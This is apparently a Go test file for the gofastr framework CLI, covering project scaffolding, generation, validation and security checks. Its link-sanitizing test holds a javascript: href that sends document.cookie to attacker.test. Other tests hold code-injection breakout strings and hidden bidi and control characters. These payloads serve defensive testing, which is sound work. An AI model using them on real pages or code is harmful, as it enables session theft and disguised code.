package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"

	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/appgen"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/clitest"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/devcmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/generatecmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/initcmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/project"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/verifycmd"
	"github.com/DonaldMurillo/gofastr/codegen"
	"github.com/DonaldMurillo/gofastr/core-ui/html"
	"github.com/DonaldMurillo/gofastr/core/render"
	"github.com/DonaldMurillo/gofastr/framework/contracts"
	"github.com/DonaldMurillo/gofastr/framework/ui"
	"github.com/DonaldMurillo/gofastr/internal/devstate"
	"gopkg.in/yaml.v3"
)

func TestAppSpecTypedBlockHelpersAreByteIdentical(t *testing.T) {
	t.Parallel()
	for _, class := range []string{"", "lead"} {
		var attrs map[string]string
		if class != "" {
			attrs = map[string]string{"class": class}
		}
		if a, b := string(render.Tag("p", attrs, render.Text("hi"))), string(html.Paragraph(html.TextConfig{Class: class}, render.Text("hi"))); a != b {
			t.Errorf("p class=%q: %q != %q", class, a, b)
		}
		if a, b := string(render.Tag("div", attrs, render.Text("hi"))), string(html.Div(html.DivConfig{Class: class}, render.Text("hi"))); a != b {
			t.Errorf("div class=%q: %q != %q", class, a, b)
		}
	}
}

func TestUILinkNeutralizesBadScheme(t *testing.T) {
	t.Parallel()
	for _, href := range []string{"javascript:fetch('//attacker.test/'+document.cookie)", "JavaScript:PWN()", "java\tscript:PWN()", "data:text/html,<script>1</script>", "vbscript:PWN()"} {
		low := strings.ToLower(string(ui.Link(ui.LinkConfig{Href: href, Text: "Create an account"})))
		for _, bad := range []string{"javascript:", "vbscript:", "data:text/html"} {
			if strings.Contains(low, bad) {
				t.Errorf("SECURITY: ui.Link rendered %q: %s", href, low)
			}
		}
	}
	if !strings.Contains(string(ui.Link(ui.LinkConfig{Href: "/register", Text: "Create an account"})), `href="/register"`) {
		t.Error("ui.Link dropped safe relative href")
	}
}

func TestAuditOracleDetectsSyntheticInjection(t *testing.T) {
	t.Parallel()
	if injected, err := clitest.AuditInjectedIdent("bad.go", "package main\n\nvar s = `x` + PWNX() + `y`\n"); err != nil || !injected {
		t.Fatalf("bad.go: injected=%v err=%v", injected, err)
	}
	if injected, _ := clitest.AuditInjectedIdent("bad2.go", "package main\n\nvar s = \"x\" + PWNX() + \"y\"\n"); !injected {
		t.Fatal("interpreted-string breakout not flagged")
	}
	if injected, err := clitest.AuditInjectedIdent("good.go", "package main\n\nvar s = \"x`+PWNX()+`y\"\n"); err != nil || injected {
		t.Fatalf("good.go: injected=%v err=%v", injected, err)
	}
}

func TestGenerateScreenInInitBuilds(t *testing.T) {
	clitest.VariantBuild(t, "cmd/gofastr/internal/initcmd/", "cmd/gofastr/internal/appgen/")
	for _, name := range []string{"with-entity", "without-entity"} {
		t.Run(name, func(t *testing.T) {
			parent := t.TempDir()
			clitest.CovT_chdir(t, parent)
			args := []string{"starter"}
			if name == "without-entity" {
				args = append(args, "--no-entity")
			}
			clitest.CovT_capStdout(t, func() { initcmd.RunInit(args) })
			dir := filepath.Join(parent, "starter")
			clitest.CovT_chdir(t, dir)
			clitest.WriteAddGoMod(t, dir, "local/starter")
			out := clitest.CovT_capStdout(t, func() { generatecmd.RunGenerate([]string{"screen", "about"}) })
			if !strings.Contains(out, "Registered") || !strings.Contains(clitest.ReadFile(t, dir, "main.go"), `site.Register("/about", &AboutScreen{}, nil)`) {
				t.Fatalf("screen not registered: %s", out)
			}
			clitest.BuildGenerated(t, dir)
		})
	}
}

func TestInitMainFailsClosedOnMigrationError(t *testing.T) {
	t.Parallel()
	work := t.TempDir()
	cmd := exec.Command(BuildGofastrBin(t), "init", "migrfail", "--module=example.com/migrfail")
	cmd.Dir = work
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	src, err := os.ReadFile(filepath.Join(work, "migrfail", "main.go"))
	if err != nil {
		t.Fatal(err)
	}
	mainSrc := string(src)
	if strings.Contains(mainSrc, "Migration warning") {
		t.Fatalf("generated main.go warns and boots on migration error")
	}
	for _, want := range []string{"framework.WithMigrations(entities.RegisterMigrations)", "framework.MainFunc(buildApp)", "return fwApp, addr, nil"} {
		if !strings.Contains(mainSrc, want) {
			t.Fatalf("main.go missing %q", want)
		}
	}
}

func assertScaffoldFilesExist(t *testing.T, dir string) {
	t.Helper()
	for _, file := range []string{"main.go", "screens.go", "entities/entities.go", "migrations/.gitkeep", ".env", ".gitignore", ".git", "go.mod"} {
		if _, err := os.Stat(filepath.Join(dir, file)); err != nil {
			t.Errorf("missing %s: %v", file, err)
		}
	}
}

func TestInitFreshDirectory(t *testing.T) {
	bin, work := BuildGofastrBin(t), t.TempDir()
	t.Setenv("GOTOOLCHAIN", "local")
	for i := range 3 {
		name := fmt.Sprintf("repro-check-%d", i)
		cmd := exec.Command(bin, "init", name, "--module=local/"+name)
		cmd.Dir = work
		out, err := cmd.CombinedOutput()
		if err != nil || strings.Count(string(out), "Created project "+name) != 1 || strings.Contains(string(out), "already exists") {
			t.Fatalf("fresh init %d: %v\n%s", i, err, out)
		}
		assertScaffoldFilesExist(t, filepath.Join(work, name))
	}
	sentinel, envPath := filepath.Join(work, "repro-check-0", "main.go"), filepath.Join(work, "repro-check-0", ".env")
	envBefore, err := os.ReadFile(envPath)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sentinel, []byte("keep this file\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(bin, "init", "repro-check-0")
	cmd.Dir = work
	out, err := cmd.CombinedOutput()
	if exit, ok := err.(*exec.ExitError); !ok || exit.ExitCode() != 1 || !strings.Contains(string(out), "already exists") || !strings.Contains(string(out), "This invocation has not written any files") || strings.Contains(string(out), "run 'gofastr init .'") {
		t.Fatalf("repeat init: %v\n%s", err, out)
	}
	if got, err := os.ReadFile(sentinel); err != nil || string(got) != "keep this file\n" {
		t.Fatalf("sentinel modified: %q %v", got, err)
	}
	if got, err := os.ReadFile(envPath); err != nil || string(got) != string(envBefore) {
		t.Fatalf(".env modified: %v", err)
	}
}

func TestInitDropsAIAgentFiles(t *testing.T) {
	t.Parallel()
	work := t.TempDir()
	cmd := exec.Command(BuildGofastrBin(t), "init", "smoke", "--no-entity")
	cmd.Dir = work
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gofastr init: %v\n%s", err, out)
	}
	for _, rel := range []string{"smoke/AGENTS.md", "smoke/CLAUDE.md", "smoke/.claude/skills/gofastr-host/SKILL.md"} {
		if _, err := os.Stat(filepath.Join(work, rel)); err != nil {
			t.Errorf("missing %s", rel)
		}
	}
	for _, rel := range []string{"smoke/DESIGN.md", "smoke/.agents"} {
		if _, err := os.Lstat(filepath.Join(work, rel)); err == nil {
			t.Errorf("unexpected %s", rel)
		}
	}
	if body, _ := os.ReadFile(filepath.Join(work, "smoke", "AGENTS.md")); !strings.Contains(string(body), "| Need | Use | Docs |") {
		t.Error("AGENTS.md missing battery table")
	}
}

func TestNewNoArgsExitsNonZero(t *testing.T) {
	t.Parallel()
	out, err := exec.Command(BuildGofastrBin(t), "new").CombinedOutput()
	if err == nil || !strings.Contains(strings.ToLower(string(out)), "usage") {
		t.Fatalf("new: err=%v out=%s", err, out)
	}
}

func TestNewHelpExitsZero(t *testing.T) {
	t.Parallel()
	out, err := exec.Command(BuildGofastrBin(t), "new", "-h").CombinedOutput()
	low := strings.ToLower(string(out))
	if err != nil || (!strings.Contains(low, "usage") && !strings.Contains(low, "resources")) {
		t.Fatalf("new -h: err=%v out=%s", err, out)
	}
}

func TestNewCLIGeneratedHandlerBuilds(t *testing.T) {
	bin, dir := BuildGofastrBin(t), t.TempDir()
	clitest.WriteTestFile(t, filepath.Join(dir, "main.go"), "package main\n\nfunc main() {}\n")
	cmd := exec.Command(bin, "new", "handler", "Ping", "--method", "GET", "--path", "/ping")
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("new handler: %v\n%s", err, out)
	}
	if _, err := os.Stat(filepath.Join(dir, "ping_handler.go")); err != nil {
		t.Fatalf("handler not scaffolded: %v", err)
	}
	ent := exec.Command(bin, "new", "entity", "User", "name:string")
	ent.Dir = dir
	if out, err := ent.CombinedOutput(); err == nil || !strings.Contains(string(out), "removed") {
		t.Fatalf("new entity should fail with removed: err=%v out=%s", err, out)
	}
}

func TestValidateCmdValidExitsZero(t *testing.T) {
	path := filepath.Join(t.TempDir(), "gofastr.yml")
	clitest.WriteFileAll(t, path, "app:\n  name: Demo\nentities:\n  - name: users\n    fields:\n      - name: username\n        type: string\n  - name: posts\n    fields:\n      - name: title\n        type: string\n      - name: author_id\n        type: relation\n        to: users\n")
	var code int
	out := clitest.CovT_capStdout(t, func() { code = clitest.CovT_capExit(t, func() { dispatch([]string{"validate", path}) }) })
	if code != -1 || !strings.Contains(out, "valid") {
		t.Fatalf("validate: code=%d out=%s", code, out)
	}
}

func TestValidateCmdBadRelationExits1(t *testing.T) {
	path := filepath.Join(t.TempDir(), "gofastr.yml")
	clitest.WriteFileAll(t, path, "entities:\n  - name: posts\n    fields:\n      - name: author_id\n        type: relation\n        to: users\n")
	var code int
	out := clitest.CovT_capOutput(t, func() { code = clitest.CovT_capExit(t, func() { dispatch([]string{"validate", path}) }) })
	if code != 1 {
		t.Fatalf("want exit 1, got %d\n%s", code, out)
	}
	for _, want := range []string{path, "author_id", `"users"`, "declare"} {
		if !strings.Contains(out, want) {
			t.Fatalf("missing %q in %s", want, out)
		}
	}
}

func checkGeneratedFileMarker(t *testing.T, rel string, marked map[string]codegen.Marker) (isGen bool) {
	t.Helper()
	m, ok := marked[filepath.ToSlash(rel)]
	if !ok {
		t.Errorf("%s has no marker", rel)
		return false
	}
	if strings.HasSuffix(rel, ".gen.go") {
		if m.Kind != codegen.KindDerived || m.Generator != "styles" {
			t.Errorf("%s marker = %#v", rel, m)
		}
		return true
	}
	if m.Kind != codegen.KindScaffold || m.Generator != "app" || m.Version != appgen.MarkerVersion(project.CliVersion()) {
		t.Errorf("%s marker = %#v", rel, m)
	}
	return false
}

func TestGeneratedAppFilesAreMarked(t *testing.T) {
	dir := t.TempDir()
	clitest.CovT_chdir(t, dir)
	bp := filepath.Join(dir, "bp.yml")
	if err := os.WriteFile(bp, []byte(clitest.ChromeAppSpecYAML()), 0o600); err != nil {
		t.Fatal(err)
	}
	clitest.CovT_capStdout(t, func() { generatecmd.RunGenerate([]string{"app", bp}) })
	entries, err := verifycmd.ScanProvenance(dir)
	if err != nil {
		t.Fatal(err)
	}
	marked := map[string]codegen.Marker{}
	for _, e := range entries {
		if e.Edited {
			t.Errorf("%s reads as edited", e.Path)
		}
		marked[e.Path] = e.Marker
	}
	goFiles, genFiles := 0, 0
	if err := filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() || !strings.HasSuffix(p, ".go") {
			return err
		}
		goFiles++
		rel, _ := filepath.Rel(dir, p)
		if checkGeneratedFileMarker(t, rel, marked) {
			genFiles++
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if goFiles == 0 || genFiles == 0 {
		t.Fatalf("goFiles=%d genFiles=%d", goFiles, genFiles)
	}
}

func TestDevMCPKeepsStdoutForTheProtocol(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	clitest.WriteTestFile(t, filepath.Join(dir, "go.mod"), "module app\n\ngo 1.27\n\nrequire github.com/DonaldMurillo/gofastr v0.1.0\n")
	app := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, `{"jsonrpc":"2.0","id":1,"result":{"tools":[{"name":"","inputSchema":{"type":"object"}}]}}`)
	}))
	defer app.Close()
	record, err := devstate.NewRecorder(dir, strings.TrimPrefix(app.URL, "http://"))
	if err != nil {
		t.Fatal(err)
	}
	defer record.Close()
	record.Started(1)
	cmd := exec.Command(BuildGofastrBin(t), "dev", "mcp", "--dir", dir)
	cmd.Stdin = strings.NewReader(`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"t","version":"1"}}}` + "\n" +
		`{"jsonrpc":"2.0","method":"notifications/initialized"}` + "\n" +
		`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"dev_status","arguments":{}}}` + "\n")
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	out, err := cmd.Output()
	if err != nil || !strings.Contains(stderr.String(), "left out") {
		t.Fatalf("dev mcp: err=%v stderr=%q", err, stderr.String())
	}
	lines := strings.Split(strings.TrimSpace(string(out)), "\n")
	if len(lines) != 2 || !strings.Contains(lines[0], "after_build") {
		t.Fatalf("stdout = %q", out)
	}
	for _, line := range lines {
		var msg struct{ Result map[string]any }
		if err := json.Unmarshal([]byte(line), &msg); err != nil || msg.Result == nil {
			t.Errorf("bad JSON-RPC: %q (%v)", line, err)
		}
	}
}

func TestCITypeScriptIsPinned(t *testing.T) {
	t.Parallel()
	var wf struct {
		Jobs map[string]struct {
			Env   map[string]string `yaml:"env"`
			Steps []struct{ Run string `yaml:"run"` } `yaml:"steps"`
		} `yaml:"jobs"`
	}
	if err := yaml.Unmarshal([]byte(workflowSource(t, "ci.yml")), &wf); err != nil {
		t.Fatalf("parse ci.yml: %v", err)
	}
	job, ok := wf.Jobs["test"]
	if !ok || job.Env["GOFASTR_REQUIRE_TSC"] != "1" {
		t.Fatalf("test job missing GOFASTR_REQUIRE_TSC=1")
	}
	version := job.Env["GOFASTR_TSC_VERSION"]
	if !regexp.MustCompile(`^[0-9]+\.[0-9]+\.[0-9]+$`).MatchString(version) {
		t.Errorf("GOFASTR_TSC_VERSION = %q", version)
	}
	installs := 0
	for _, s := range job.Steps {
		if strings.Contains(s.Run, "typescript") {
			installs++
			if !strings.Contains(s.Run, `npm install -g "typescript@${GOFASTR_TSC_VERSION}"`) && !strings.Contains(s.Run, "npm install -g typescript@"+version+" ") {
				t.Errorf("ts install mismatch: %q", s.Run)
			}
		}
	}
	if installs != 1 {
		t.Errorf("installs = %d", installs)
	}
}

const pgSwitchSpec = `app:
  name: PgSwitch
  module: github.com/DonaldMurillo/gofastr/examples/pgswitch
  db:
    driver: postgres
entities:
  - name: widgets
    crud: true
    fields:
      - name: title
        type: string
        required: true
screens:
  - name: home
    route: /
    body:
      - kind: entity_list
        entity: widgets
        fields: [title]
`

func TestPostgresSpecAppBootsOnSQLite(t *testing.T) {
	if testing.Short() {
		t.Skip("generates, builds, and boots an app")
	}
	clitest.VariantBuild(t, "cmd/gofastr/internal/appgen/")
	fixture := filepath.Join(t.TempDir(), "gofastr.yml")
	if err := os.WriteFile(fixture, []byte(pgSwitchSpec), 0o600); err != nil {
		t.Fatal(err)
	}
	bin, appDir := exampleTree(t, fixture, "pgswitch")
	t.Setenv("DB_DRIVER", "sqlite")
	baseURL, output, _ := bootGeneratedApp(t, "pgswitch", bin, appDir)
	if strings.Contains(output.String(), "unknown driver") {
		t.Fatalf("unknown driver:\n%s", output.String())
	}
	resp, err := bootProbeClient.Get(baseURL + "/")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode >= 500 {
		t.Fatalf("status %d:\n%s", resp.StatusCode, output.String())
	}
}

var hostileRunes = []struct {
	name string
	r    rune
}{{"RLO U+202E", '\u202E'}, {"LRI U+2066", '\u2066'}, {"CSI-8bit U+009B", '\u009B'}, {"OSC-8bit U+009D", '\u009D'}, {"ZWSP U+200B", '\u200B'}, {"BOM U+FEFF", '\uFEFF'}}

const verifyHostileLine = "const es = new EventSource(\"/x\u202Erevo\u2066\u009Bcmd\u009D\u200Bhidden\uFEFF\"); // stream"

func assertNoHostile(t *testing.T, label, out string) {
	t.Helper()
	for _, h := range hostileRunes {
		if strings.ContainsRune(out, h.r) {
			t.Errorf("SECURITY: %s carries %s", label, h.name)
		}
	}
}

func TestVerifyReportScrubBidiAndC1(t *testing.T) {
	dir := clitest.WriteModule(t, map[string]string{"stream.go": "package main\n\nconst js = `" + verifyHostileLine + "`\n"})
	out, _ := captureVerify(t, []string{"--root", dir, "--no-vet"})
	if !strings.Contains(out, "EventSource") || strings.ContainsRune(out, 0x1b) {
		t.Fatalf("verify report check failed:\n%s", out)
	}
	assertNoHostile(t, "verify report", out)
	rule, ok := contracts.LookupRule(contracts.RuleBespokeEventSource)
	if !ok {
		t.Fatal("rule missing")
	}
	report := &contracts.Report{FailOn: contracts.SeverityWarn, Diagnostics: []contracts.Diagnostic{{
		RuleID: rule.ID, Slug: rule.Slug, File: "ev\u202Eil.js", Line: 1,
		Message: "bespoke EventSource: matched `new EventSource(\x1b[31m\u009B\u202E)`" + verifyHostileLine,
	}}}
	summary := devcmd.NewDevContractWatch(".").Summarise(report)
	if !strings.Contains(summary, "EventSource") || strings.ContainsRune(summary, 0x1b) {
		t.Fatalf("dev summary check failed:\n%s", summary)
	}
	assertNoHostile(t, "dev-loop summary", summary)
}
